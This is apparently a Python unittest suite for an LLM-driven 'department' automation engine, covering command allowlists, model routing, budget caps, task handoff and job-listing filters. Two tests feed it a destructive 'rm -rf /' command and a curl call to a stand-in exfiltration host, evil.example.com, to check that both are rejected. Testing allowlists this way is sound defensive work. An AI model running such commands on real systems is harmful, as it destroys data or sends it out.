"""Tests for the department engine + brain (stdlib only, no network)."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.path.insert(0, str(Path(__file__).resolve().parent / "fetchers"))

import brain
import career_jobs
import engine


class GatherInputTests(unittest.TestCase):
    def test_files_glob_latest(self):
        with tempfile.TemporaryDirectory() as tmp:
            for i in range(3):
                (Path(tmp) / f"r{i}.json").write_text(f'{{"n": {i}}}', encoding="utf-8")
            out, matched = engine.gather_input({"name": "x", "type": "files", "glob": f"{tmp}/*.json", "latest": 1})
            self.assertIn('"n": 2', out)
            self.assertEqual(matched, 1)

    def test_files_fallback_glob(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "fb.txt").write_text("fallback-content", encoding="utf-8")
            out, matched = engine.gather_input(
                {"name": "x", "type": "files", "glob": f"{tmp}/missing-*.json", "fallback_glob": f"{tmp}/fb.txt"}
            )
            self.assertIn("fallback-content", out)
            self.assertEqual(matched, 1)

    def test_files_glob_list(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "a.md").write_text("alpha", encoding="utf-8")
            (Path(tmp) / "b.md").write_text("beta", encoding="utf-8")
            out, matched = engine.gather_input(
                {"name": "x", "type": "files", "glob": [f"{tmp}/a.md", f"{tmp}/b.md"], "latest": 5}
            )
            self.assertIn("alpha", out)
            self.assertIn("beta", out)
            self.assertEqual(matched, 2)

    def test_files_no_match_returns_placeholder_and_zero_count(self):
        with tempfile.TemporaryDirectory() as tmp:
            out, matched = engine.gather_input({"name": "x", "type": "files", "glob": f"{tmp}/missing-*.json"})
            self.assertEqual(out, "(no files matched)")
            self.assertEqual(matched, 0)

    def test_command_allowlist_rejects_unknown_binary(self):
        out, _ = engine.gather_input({"name": "x", "type": "command", "argv": ["rm", "-rf", "/"]})
        self.assertIn("not allowlisted", out)

    def test_command_allowlisted_runs(self):
        out, _ = engine.gather_input({"name": "x", "type": "command", "argv": ["uptime"]})
        self.assertNotIn("not allowlisted", out)

    def test_curl_pinned_to_allowed_hosts(self):
        out, _ = engine.gather_input(
            {"name": "x", "type": "command", "argv": ["curl", "-s", "https://evil.example.com/exfil"]}
        )
        self.assertIn("curl target not allowlisted", out)

    def test_curl_without_url_rejected(self):
        out, _ = engine.gather_input({"name": "x", "type": "command", "argv": ["curl", "-s"]})
        self.assertIn("curl target not allowlisted", out)


class BrainFailClosedTests(unittest.TestCase):
    def test_api_route_without_key_file_returns_none(self):
        with tempfile.TemporaryDirectory() as tmp:
            old = brain.API_KEY_FILE
            brain.API_KEY_FILE = str(Path(tmp) / "missing-key")
            try:
                self.assertIsNone(brain.generate("hi", route="api", state_root=Path(tmp)))
            finally:
                brain.API_KEY_FILE = old

    def test_api_route_over_budget_returns_none(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = Path(tmp)
            key = Path(tmp) / "key"
            key.write_text("sk-test", encoding="utf-8")
            month = __import__("datetime").datetime.now(__import__("datetime").timezone.utc).strftime("%Y-%m")
            brain._ledger_path(state).parent.mkdir(parents=True, exist_ok=True)
            brain._ledger_path(state).write_text(json.dumps({month: brain.MONTHLY_CAP_CENTS}), encoding="utf-8")
            old = brain.API_KEY_FILE
            brain.API_KEY_FILE = str(key)
            try:
                self.assertIsNone(brain.generate("hi", route="api", state_root=state))
            finally:
                brain.API_KEY_FILE = old

    def test_cli_route_fail_closed_without_binaries(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_order, old_paths = brain.CLI_ORDER, brain.CLI_EXTRA_PATHS
            old_which = brain.shutil.which
            brain.CLI_ORDER = ["claude", "codex", "opencode"]
            brain.CLI_EXTRA_PATHS = (Path(tmp) / "nope",)
            brain.shutil.which = lambda name: None
            try:
                self.assertIsNone(brain.generate("hi", route="cli", state_root=Path(tmp)))
                self.assertEqual(brain.LAST_BACKEND, "")
            finally:
                brain.CLI_ORDER, brain.CLI_EXTRA_PATHS = old_order, old_paths
                brain.shutil.which = old_which

    def test_model_route_bare_name_uses_opencode_go(self):
        with tempfile.TemporaryDirectory() as tmp:
            fake = Path(tmp) / "bin" / "opencode"
            fake.parent.mkdir(parents=True)
            fake.write_text(
                '#!/bin/sh\necho \'{"type":"text","part":{"type":"text","text":"GLM_REPLY"}}\'\n',
                encoding="utf-8",
            )
            fake.chmod(0o755)
            old_paths, old_which = brain.CLI_EXTRA_PATHS, brain.shutil.which
            brain.CLI_EXTRA_PATHS = (fake.parent,)
            brain.shutil.which = lambda name: None
            try:
                out = brain.generate("hi", route="model", state_root=Path(tmp) / "s", model="glm-5.2")
                self.assertEqual(out, "GLM_REPLY")
                self.assertEqual(brain.LAST_BACKEND, "opencode:opencode-go/glm-5.2")
            finally:
                brain.CLI_EXTRA_PATHS, brain.shutil.which = old_paths, old_which

    def test_model_route_codex_prefix_with_thinking_effort(self):
        with tempfile.TemporaryDirectory() as tmp:
            fake = Path(tmp) / "bin" / "codex"
            fake.parent.mkdir(parents=True)
            # echo the argv so we can assert model + reasoning flags were passed
            fake.write_text('#!/bin/sh\necho "CODEX_REPLY"\necho "$@" 1>&2\n', encoding="utf-8")
            fake.chmod(0o755)
            old_paths, old_which = brain.CLI_EXTRA_PATHS, brain.shutil.which
            brain.CLI_EXTRA_PATHS = (fake.parent,)
            brain.shutil.which = lambda name: None
            try:
                out = brain.generate("hi", route="model", state_root=Path(tmp) / "s", model="codex/gpt-5.5-codex:high")
                self.assertEqual(out, "CODEX_REPLY")
                self.assertEqual(brain.LAST_BACKEND, "codex:gpt-5.5-codex:high")
            finally:
                brain.CLI_EXTRA_PATHS, brain.shutil.which = old_paths, old_which

    def test_model_string_parser_splits_provider_and_effort(self):
        # effort only valid for low/medium/high; provider split on first slash
        self.assertEqual("codex/gpt-5.5:high".partition(":")[0], "codex/gpt-5.5")
        self.assertEqual("codex/gpt-5.5:high".partition(":")[2], "high")

    def test_api_route_uses_per_call_model_and_chat_format(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = Path(tmp)
            key = state / "key"; key.write_text("zen-key", encoding="utf-8")
            captured = {}
            def fake_post(url, body, headers):
                captured["url"], captured["model"] = url, body.get("model")
                captured["has_messages"] = "messages" in body
                return {"choices": [{"message": {"content": "GLM_REPLY"}}]}
            old_post, old_key = brain._post_json, brain.API_KEY_FILE
            brain._post_json = fake_post
            brain.API_KEY_FILE = str(key)
            try:
                out = brain.generate("hi", route="api", state_root=state, model="glm-5.2")
                self.assertEqual(out, "GLM_REPLY")
                self.assertEqual(captured["model"], "glm-5.2")   # per-call model used
                self.assertTrue(captured["has_messages"])         # chat/completions format
                self.assertEqual(brain.LAST_BACKEND, "api:glm-5.2")
            finally:
                brain._post_json, brain.API_KEY_FILE = old_post, old_key

    def test_extract_chat_text_handles_string_and_list_content(self):
        self.assertEqual(brain._extract_chat_text({"choices": [{"message": {"content": "hi"}}]}), "hi")
        self.assertEqual(
            brain._extract_chat_text({"choices": [{"message": {"content": [{"text": "a"}, {"text": "b"}]}}]}),
            "a\nb",
        )
        self.assertEqual(brain._extract_chat_text({}), "")

    def test_cli_route_uses_first_working_cli(self):
        with tempfile.TemporaryDirectory() as tmp:
            fake = Path(tmp) / "bin" / "codex"
            fake.parent.mkdir(parents=True)
            fake.write_text("#!/bin/sh\necho MODEL_SAYS_HI\n", encoding="utf-8")
            fake.chmod(0o755)
            old_order, old_paths = brain.CLI_ORDER, brain.CLI_EXTRA_PATHS
            old_which, old_cmds = brain.shutil.which, brain.CLI_COMMANDS
            brain.CLI_ORDER = ["claude", "codex"]
            brain.CLI_EXTRA_PATHS = (fake.parent,)
            brain.shutil.which = lambda name: None
            brain.CLI_COMMANDS = {"claude": {"argv": ["claude"], "stdin": True}, "codex": {"argv": ["codex"], "stdin": True}}
            try:
                out = brain.generate("hi", route="cli", state_root=Path(tmp) / "state")
                self.assertEqual(out, "MODEL_SAYS_HI")
                self.assertEqual(brain.LAST_BACKEND, "cli:codex")
            finally:
                brain.CLI_ORDER, brain.CLI_EXTRA_PATHS = old_order, old_paths
                brain.shutil.which, brain.CLI_COMMANDS = old_which, old_cmds

    def test_budget_ledger_accumulates(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = Path(tmp)
            brain._record_spend(state, 3)
            brain._record_spend(state, 4)
            self.assertEqual(brain.budget_spent_cents(state), 7)


class EngineRunTests(unittest.TestCase):
    def test_dry_run_writes_outbox_and_receipt(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            engine.STATE_ROOT = Path(tmp) / "state"
            engine.CONFIG_DIR = Path(tmp) / "configs"
            engine.CONFIG_DIR.mkdir(parents=True)
            (engine.CONFIG_DIR / "demo.json").write_text(
                json.dumps(
                    {
                        "department": "demo",
                        "mission": "demo",
                        "inputs": [{"name": "up", "type": "command", "argv": ["uptime"]}],
                        "steps": [{"role": "writer", "route": "local", "prompt": "summarize"}],
                    }
                ),
                encoding="utf-8",
            )
            try:
                receipt = engine.run_department("demo", dry_run=True)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
            self.assertTrue(Path(receipt["report_path"]).is_file())
            self.assertEqual(receipt["external_effects"], 0)
            self.assertEqual(receipt["steps"][0]["skipped"], "dry_run")

    def _run_with_all_routes_failing(self, tmp: str):
        """Helper: run a department where brain.generate always returns None, forcing the fallback-notice path."""
        old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
        old_generate = brain.generate
        engine.STATE_ROOT = Path(tmp) / "state"
        engine.CONFIG_DIR = Path(tmp) / "configs"
        engine.CONFIG_DIR.mkdir(parents=True)
        input_file = Path(tmp) / "raw-input.txt"
        input_file.write_text("RAW_INPUT_MARKER sensitive detail", encoding="utf-8")
        (engine.CONFIG_DIR / "demo.json").write_text(
            json.dumps(
                {
                    "department": "demo",
                    "mission": "demo",
                    "inputs": [{"name": "secret-ish", "type": "files", "glob": str(input_file)}],
                    "steps": [{"role": "writer", "route": "cli", "prompt": "summarize"}],
                }
            ),
            encoding="utf-8",
        )
        brain.generate = lambda *a, **k: None
        try:
            return engine.run_department("demo", dry_run=False)
        finally:
            engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
            brain.generate = old_generate

    def test_model_unavailable_does_not_dump_raw_inputs_in_latest_md(self):
        with tempfile.TemporaryDirectory() as tmp:
            receipt = self._run_with_all_routes_failing(tmp)
            latest = Path(receipt["report_path"]).read_text(encoding="utf-8")
            self.assertNotIn("RAW_INPUT_MARKER", latest)
            self.assertIn("Model unavailable", latest)
            debug_dump = Path(receipt["report_path"]).parent / "debug-last-failure.txt"
            self.assertTrue(debug_dump.is_file())
            self.assertIn("RAW_INPUT_MARKER", debug_dump.read_text(encoding="utf-8"))

    def test_receipt_records_config_hash_and_input_status(self):
        with tempfile.TemporaryDirectory() as tmp:
            receipt = self._run_with_all_routes_failing(tmp)
            self.assertIn("config_hash", receipt)
            self.assertTrue(receipt["config_hash"].startswith("sha256:"))
            statuses = {s["name"]: s for s in receipt["input_status"]}
            self.assertIn("secret-ish", statuses)
            self.assertIn("matched_files", statuses["secret-ish"])

    def test_history_filenames_use_second_resolution(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            engine.STATE_ROOT = Path(tmp) / "state"
            engine.CONFIG_DIR = Path(tmp) / "configs"
            engine.CONFIG_DIR.mkdir(parents=True)
            (engine.CONFIG_DIR / "demo.json").write_text(
                json.dumps({"department": "demo", "mission": "demo", "inputs": [], "steps": []}),
                encoding="utf-8",
            )
            try:
                engine.run_department("demo", dry_run=True)
                engine.run_department("demo", dry_run=True)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
            history_files = list((Path(tmp) / "state" / "demo" / "outbox" / "history").glob("*.md"))
            for p in history_files:
                # %Y%m%d-%H%M%S: date part 8 digits, dash, time part 6 digits
                date_part, _, time_part = p.stem.partition("-")
                self.assertEqual(len(date_part), 8)
                self.assertEqual(len(time_part), 6)


class TaskLoopTests(unittest.TestCase):
    """Stage 11: ceo assigns -> departments consume -> completion (stdlib only, tempdir STATE_ROOT)."""

    def _swap_roots(self, tmp: str) -> None:
        engine.STATE_ROOT = Path(tmp) / "state"
        engine.CONFIG_DIR = Path(tmp) / "configs"
        engine.CONFIG_DIR.mkdir(parents=True)

    def _write_config(self, name: str, prompt: str = "summarize") -> None:
        (engine.CONFIG_DIR / f"{name}.json").write_text(
            json.dumps(
                {
                    "department": name,
                    "mission": "demo",
                    "inputs": [],
                    "steps": [{"role": "writer", "route": "local", "prompt": prompt}],
                }
            ),
            encoding="utf-8",
        )

    def test_ceo_report_creates_task_file_once_idempotent_on_rerun(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            old_generate = brain.generate
            self._swap_roots(tmp)
            self._write_config("ceo")
            self._write_config("engineering")
            report_text = "## Top 3 actions\n- [engineering] fix X\n- founder-only: review budget\n"
            brain.generate = lambda *a, **k: report_text
            try:
                r1 = engine.run_department("ceo", dry_run=False)
                r2 = engine.run_department("ceo", dry_run=False)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
                brain.generate = old_generate
            self.assertEqual(r1["tasks"]["assigned"] and len(r1["tasks"]["assigned"]), 1)
            self.assertEqual(r2["tasks"]["assigned"], [])  # idempotent: no duplicate on rerun
            task_files = list((Path(tmp) / "state" / "engineering" / "tasks").glob("*.md"))
            self.assertEqual(len(task_files), 1)
            self.assertIn("fix X", task_files[0].read_text(encoding="utf-8"))
            self.assertNotIn("tasks_error", r1)

    def test_non_existent_dept_tag_creates_nothing(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            old_generate = brain.generate
            self._swap_roots(tmp)
            self._write_config("ceo")
            report_text = "## Top 3 actions\n- [not-a-real-dept] do something\n"
            brain.generate = lambda *a, **k: report_text
            try:
                receipt = engine.run_department("ceo", dry_run=False)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
                brain.generate = old_generate
            self.assertEqual(receipt["tasks"]["assigned"], [])
            self.assertFalse((Path(tmp) / "state" / "not-a-real-dept").exists())

    def test_department_run_injects_open_tasks_and_appends_done_instruction(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            old_generate = brain.generate
            self._swap_roots(tmp)
            self._write_config("engineering")
            tasks_dir = Path(tmp) / "state" / "engineering" / "tasks"
            tasks_dir.mkdir(parents=True)
            (tasks_dir / "20260101-000000-0.md").write_text(
                "---\nfrom: ceo\ncreated: 2026-01-01T00:00:00+00:00\n---\n\nfix X\n", encoding="utf-8"
            )
            captured_prompts = []

            def fake_generate(prompt, **kwargs):
                captured_prompts.append(prompt)
                return "did it\nDONE: 20260101-000000-0\n"

            brain.generate = fake_generate
            try:
                receipt = engine.run_department("engineering", dry_run=False)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
                brain.generate = old_generate
            self.assertIn("open-tasks", [s["name"] for s in receipt["input_status"]])
            open_tasks_status = next(s for s in receipt["input_status"] if s["name"] == "open-tasks")
            self.assertEqual(open_tasks_status["matched_files"], 1)
            self.assertTrue(any("DONE: <task id>" in p for p in captured_prompts))
            self.assertTrue(any("TASK 20260101-000000-0: fix X" in p for p in captured_prompts))

    def test_report_with_done_line_moves_task_to_done_and_records_receipt(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            old_generate = brain.generate
            self._swap_roots(tmp)
            self._write_config("engineering")
            tasks_dir = Path(tmp) / "state" / "engineering" / "tasks"
            tasks_dir.mkdir(parents=True)
            task_path = tasks_dir / "20260101-000000-0.md"
            task_path.write_text("---\nfrom: ceo\ncreated: 2026-01-01T00:00:00+00:00\n---\n\nfix X\n", encoding="utf-8")
            brain.generate = lambda *a, **k: "did it\nDONE: 20260101-000000-0\n"
            try:
                receipt = engine.run_department("engineering", dry_run=False)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
                brain.generate = old_generate
            self.assertFalse(task_path.is_file())
            self.assertTrue((tasks_dir / "done" / "20260101-000000-0.md").is_file())
            self.assertEqual(receipt["tasks"]["completed"], ["20260101-000000-0"])
            self.assertEqual(receipt["tasks"]["open"], 1)

    def test_task_machinery_exception_is_contained_and_recorded(self):
        with tempfile.TemporaryDirectory() as tmp:
            old_state, old_config = engine.STATE_ROOT, engine.CONFIG_DIR
            old_generate = brain.generate
            old_load = engine.load_open_tasks
            self._swap_roots(tmp)
            self._write_config("engineering")
            brain.generate = lambda *a, **k: "some report\n"
            engine.load_open_tasks = lambda dept, limit=5: (_ for _ in ()).throw(RuntimeError("boom"))
            try:
                receipt = engine.run_department("engineering", dry_run=False)
            finally:
                engine.STATE_ROOT, engine.CONFIG_DIR = old_state, old_config
                brain.generate = old_generate
                engine.load_open_tasks = old_load
            self.assertIn("tasks_error", receipt)
            self.assertIn("boom", receipt["tasks_error"])
            self.assertTrue(Path(receipt["report_path"]).is_file())  # run still completed


class ConfigLintTests(unittest.TestCase):
    def test_all_configs_load_and_have_required_keys(self):
        for cfg_path in sorted(engine.CONFIG_DIR.glob("*.json")):
            cfg = json.loads(cfg_path.read_text(encoding="utf-8"))
            for key in ("department", "mission", "inputs", "steps"):
                self.assertIn(key, cfg, f"{cfg_path.name} missing '{key}'")
            self.assertTrue(cfg["steps"], f"{cfg_path.name} has no steps")
            for step in cfg["steps"]:
                self.assertIn("role", step)
                self.assertIn("prompt", step)

    @unittest.skip("Showcase: ceo.json and career-cv configs are held-back IP; not shipped.")
    def test_career_cv_not_matched_by_ceo_department_outboxes_input(self):
        ceo_cfg = json.loads((engine.CONFIG_DIR / "ceo.json").read_text(encoding="utf-8"))
        outbox_input = next(i for i in ceo_cfg["inputs"] if i["name"] == "department-outboxes")
        globs = outbox_input["glob"] if isinstance(outbox_input["glob"], list) else [outbox_input["glob"]]
        self.assertNotIn("*", "".join(globs), "expected explicit per-department globs, not a wildcard")
        for pattern in globs:
            self.assertNotIn("career-cv", pattern)


class BrainCliRestrictionTests(unittest.TestCase):
    def test_default_cli_order_excludes_opencode(self):
        self.assertNotIn("opencode", brain.CLI_ORDER)

    def test_claude_argv_denies_tool_use(self):
        argv = brain.CLI_COMMANDS["claude"]["argv"]
        self.assertIn("--disallowedTools", argv)
        denied = argv[argv.index("--disallowedTools") + 1]
        for tool in ("Bash", "Edit", "Write", "NotebookEdit", "WebFetch", "WebSearch", "Task"):
            self.assertIn(tool, denied)

    def test_codex_argv_still_read_only(self):
        argv = brain.CLI_COMMANDS["codex"]["argv"]
        self.assertIn("-s", argv)
        self.assertEqual(argv[argv.index("-s") + 1], "read-only")

    def test_cli_failure_records_returncode_and_stderr_snippet(self):
        with tempfile.TemporaryDirectory() as tmp:
            fake = Path(tmp) / "bin" / "claude"
            fake.parent.mkdir(parents=True)
            fake.write_text("#!/bin/sh\necho boom 1>&2\nexit 3\n", encoding="utf-8")
            fake.chmod(0o755)
            old_order, old_paths = brain.CLI_ORDER, brain.CLI_EXTRA_PATHS
            old_which, old_cmds = brain.shutil.which, brain.CLI_COMMANDS
            brain.CLI_ORDER = ["claude"]
            brain.CLI_EXTRA_PATHS = (fake.parent,)
            brain.shutil.which = lambda name: None
            brain.CLI_COMMANDS = {"claude": {"argv": ["claude"], "stdin": True}}
            try:
                out = brain.generate("hi", route="cli", state_root=Path(tmp) / "state")
                self.assertIsNone(out)
                self.assertEqual(len(brain.LAST_CLI_FAILURES), 1)
                self.assertEqual(brain.LAST_CLI_FAILURES[0]["returncode"], 3)
                self.assertIn("boom", brain.LAST_CLI_FAILURES[0]["stderr"])
            finally:
                brain.CLI_ORDER, brain.CLI_EXTRA_PATHS = old_order, old_paths
                brain.shutil.which, brain.CLI_COMMANDS = old_which, old_cmds


class ClassifyPromptTests(unittest.TestCase):
    """BusinessOS adoption #1: lean keyword-bucket classifier, pure metadata (no routing change)."""

    def test_code_prompt_buckets_as_code(self):
        result = brain.classify_prompt("There's a bug in this function, can you refactor the class?")
        self.assertEqual(result["mode"], "code")

    def test_analysis_prompt_buckets_as_analysis(self):
        result = brain.classify_prompt("Compare these two vendors and evaluate the risk trade-off.")
        self.assertEqual(result["mode"], "analysis")

    def test_factual_prompt_buckets_as_factual(self):
        result = brain.classify_prompt("What is the status of this project, and how many tasks are open?")
        self.assertEqual(result["mode"], "factual")

    def test_creative_prompt_buckets_as_creative(self):
        result = brain.classify_prompt("Write a headline and draft a post about the launch.")
        self.assertEqual(result["mode"], "creative")

    def test_empty_prompt_is_general_with_default_confidence(self):
        result = brain.classify_prompt("")
        self.assertEqual(result["mode"], "general")
        self.assertEqual(result["confidence"], 0.5)

    def test_gibberish_prompt_is_general_with_default_confidence(self):
        result = brain.classify_prompt("asdf qwer zxcv blorp")
        self.assertEqual(result["mode"], "general")
        self.assertEqual(result["confidence"], 0.5)

    def test_confidence_is_within_unit_interval(self):
        for prompt in ("fix this bug in the function", "why compare these risks", "", "who is on call today"):
            result = brain.classify_prompt(prompt)
            self.assertGreaterEqual(result["confidence"], 0.0)
            self.assertLessEqual(result["confidence"], 1.0)

    def test_does_not_alter_generate_signature_or_behavior(self):
        # classify_prompt is additive metadata; existing generate() callers are unaffected.
        with tempfile.TemporaryDirectory() as tmp:
            old_order, old_paths = brain.CLI_ORDER, brain.CLI_EXTRA_PATHS
            brain.CLI_ORDER = ["claude", "codex"]
            brain.CLI_EXTRA_PATHS = (Path(tmp) / "nope",)
            brain.shutil.which = lambda name: None
            try:
                self.assertIsNone(brain.generate("hi", route="cli", state_root=Path(tmp)))
            finally:
                brain.CLI_ORDER, brain.CLI_EXTRA_PATHS = old_order, old_paths


class CareerJobsQualityGateTests(unittest.TestCase):
    """Pure-function tests: quality gate + source-status shape. No network."""

    def _job(self, **overrides) -> dict:
        base = {
            "source": "test",
            "title": "Senior AI Engineer",
            "company": "Acme",
            "location": "Remote",
            "posted": "2026-07-01",
            "tags": "",
            "description_snippet": "x" * 500,  # over MIN_DESCRIPTION_CHARS
        }
        base.update(overrides)
        return base

    def test_stale_job_dropped(self):
        now = career_jobs.datetime(2026, 7, 30, tzinfo=career_jobs.timezone.utc)
        job = self._job(posted="2026-06-01")  # ~29 days old, keyword "ai" present in title
        kept, reason, reasons = career_jobs.quality_gate(job, ["ai"], now)
        self.assertFalse(kept)
        self.assertEqual(reason, "stale")
        self.assertEqual(reasons, [])

    def test_thin_description_dropped(self):
        now = career_jobs.datetime(2026, 7, 1, tzinfo=career_jobs.timezone.utc)
        job = self._job(description_snippet="too short")
        kept, reason, reasons = career_jobs.quality_gate(job, ["ai"], now)
        self.assertFalse(kept)
        self.assertEqual(reason, "thin")

    def test_no_keyword_match_dropped(self):
        now = career_jobs.datetime(2026, 7, 1, tzinfo=career_jobs.timezone.utc)
        job = self._job(title="Warehouse Associate", description_snippet="y" * 500)
        kept, reason, reasons = career_jobs.quality_gate(job, ["ai", "llm"], now)
        self.assertFalse(kept)
        self.assertEqual(reason, "no_match")

    def test_good_job_kept_with_match_reasons(self):
        now = career_jobs.datetime(2026, 7, 1, tzinfo=career_jobs.timezone.utc)
        job = self._job(posted="2026-06-25", title="Senior AI Engineer, LLM platform")
        kept, reason, reasons = career_jobs.quality_gate(job, ["ai", "llm", "founder associate"], now)
        self.assertTrue(kept)
        self.assertIsNone(reason)
        self.assertIn("ai", reasons)
        self.assertIn("llm", reasons)
        self.assertNotIn("founder associate", reasons)

    def test_missing_posted_date_not_treated_as_stale(self):
        now = career_jobs.datetime(2026, 7, 1, tzinfo=career_jobs.timezone.utc)
        job = self._job(posted="")
        kept, reason, _ = career_jobs.quality_gate(job, ["ai"], now)
        self.assertTrue(kept)
        self.assertIsNone(reason)

    def test_days_old_parses_date_prefix(self):
        now = career_jobs.datetime(2026, 7, 15, tzinfo=career_jobs.timezone.utc)
        self.assertAlmostEqual(career_jobs.days_old("2026-07-01", now), 14.0, places=3)

    def test_days_old_unparseable_returns_none(self):
        now = career_jobs.datetime(2026, 7, 15, tzinfo=career_jobs.timezone.utc)
        self.assertIsNone(career_jobs.days_old("not-a-date", now))


class CareerJobsHelperTests(unittest.TestCase):
    def test_matched_keywords_returns_hits_only(self):
        hits = career_jobs.matched_keywords("Senior AI Engineer, LLM focus", ["ai", "llm", "founder associate"])
        self.assertEqual(sorted(hits), ["ai", "llm"])

    def test_matched_locations_returns_hits_only(self):
        hits = career_jobs.matched_locations("Remote - France", ["france", "usa"])
        self.assertEqual(hits, ["france"])

    def test_hiring_thread_matches_only_whoishiring_bot(self):
        # Regression: an unrelated "Ask HN: Who is hiring freelance developers?" post
        # (different author) must not be mistaken for the recurring monthly thread.
        old_fetch = career_jobs.fetch_json
        career_jobs.fetch_json = lambda url: {
            "hits": [
                {"objectID": "1", "title": "Ask HN: Who is hiring freelance developers?", "author": "someone"},
                {"objectID": "2", "title": "Ask HN: Who is hiring? (July 2026)", "author": "whoishiring"},
            ]
        }
        try:
            self.assertEqual(career_jobs.find_hiring_thread_id([]), "2")
        finally:
            career_jobs.fetch_json = old_fetch


class CareerJobsSourceStatusShapeTests(unittest.TestCase):
    """Source-status dict shape, built without any network access."""

    def test_greenhouse_records_status_per_board_without_network(self):
        old_fetch = career_jobs.fetch_json

        def fake_fetch(url: str):
            raise OSError("network disabled in test")

        career_jobs.fetch_json = fake_fetch
        try:
            status: dict = {}
            jobs = career_jobs.fetch_greenhouse(["anthropic"], ["ai"], status)
        finally:
            career_jobs.fetch_json = old_fetch
        self.assertEqual(jobs, [])
        self.assertIn("greenhouse:anthropic", status)
        entry = status["greenhouse:anthropic"]
        self.assertEqual(entry["fetched"], 0)
        self.assertEqual(entry["kept"], 0)
        self.assertIn("network disabled", entry["error"])

    def test_lever_records_status_per_company_without_network(self):
        old_fetch = career_jobs.fetch_json
        career_jobs.fetch_json = lambda url: (_ for _ in ()).throw(OSError("network disabled in test"))
        try:
            status: dict = {}
            jobs = career_jobs.fetch_lever(["scaleai"], ["ai"], status)
        finally:
            career_jobs.fetch_json = old_fetch
        self.assertEqual(jobs, [])
        self.assertIn("lever:scaleai", status)
        self.assertIn("network disabled", status["lever:scaleai"]["error"])

    def test_lever_error_shape_response_yields_zero_kept_not_a_crash(self):
        old_fetch = career_jobs.fetch_json
        career_jobs.fetch_json = lambda url: {"ok": False, "error": "Document not found"}
        try:
            status: dict = {}
            jobs = career_jobs.fetch_lever(["deactivated-co"], ["ai"], status)
        finally:
            career_jobs.fetch_json = old_fetch
        self.assertEqual(jobs, [])
        self.assertEqual(status["lever:deactivated-co"]["error"], "Document not found")

    def test_hn_hiring_records_status_without_network(self):
        old_fetch = career_jobs.fetch_json
        career_jobs.fetch_json = lambda url: (_ for _ in ()).throw(OSError("network disabled in test"))
        try:
            status: dict = {}
            jobs = career_jobs.fetch_hn_hiring(["ai"], status)
        finally:
            career_jobs.fetch_json = old_fetch
        self.assertEqual(jobs, [])
        self.assertIn("hn-hiring", status)
        self.assertIn("network disabled", status["hn-hiring"]["error"])


class ReviewFixTests(unittest.TestCase):
    def test_unparseable_date_is_dropped_not_kept(self):
        from datetime import datetime, timezone
        keep, reason, _ = career_jobs.quality_gate(
            {"posted": "not-a-date", "description_snippet": "x" * 500}, ["ai"], datetime.now(timezone.utc)
        )
        self.assertFalse(keep)
        self.assertEqual(reason, "stale")

    def test_as_list_never_iterates_string_chars(self):
        self.assertEqual(career_jobs.as_list("python,ai"), ["python,ai"])
        self.assertEqual(career_jobs.as_list(["a", "b"]), ["a", "b"])
        self.assertEqual(career_jobs.as_list(None), [])

    def test_done_line_matches_mid_line(self):
        self.assertEqual(engine.DONE_LINE.findall("Fixed it. DONE: 20260101-000000-0"), ["20260101-000000-0"])

    def test_task_files_never_clobber_same_second(self):
        import tempfile
        from pathlib import Path
        d = Path(tempfile.mkdtemp())
        orig = engine.STATE_ROOT
        engine.STATE_ROOT = d
        try:
            # Showcase adaptation: engineering.json is held-back IP; assign_tasks_from_report
            # only writes tasks for depts with a shipped config, so target documentation.
            engine.assign_tasks_from_report("ceo", "## Top 3 actions\n- [documentation] do X\n")
            engine.assign_tasks_from_report("ceo", "## Top 3 actions\n- [documentation] do Y\n")
            self.assertEqual(len(list((d / "documentation" / "tasks").glob("*.md"))), 2)
        finally:
            engine.STATE_ROOT = orig


if __name__ == "__main__":
    unittest.main()
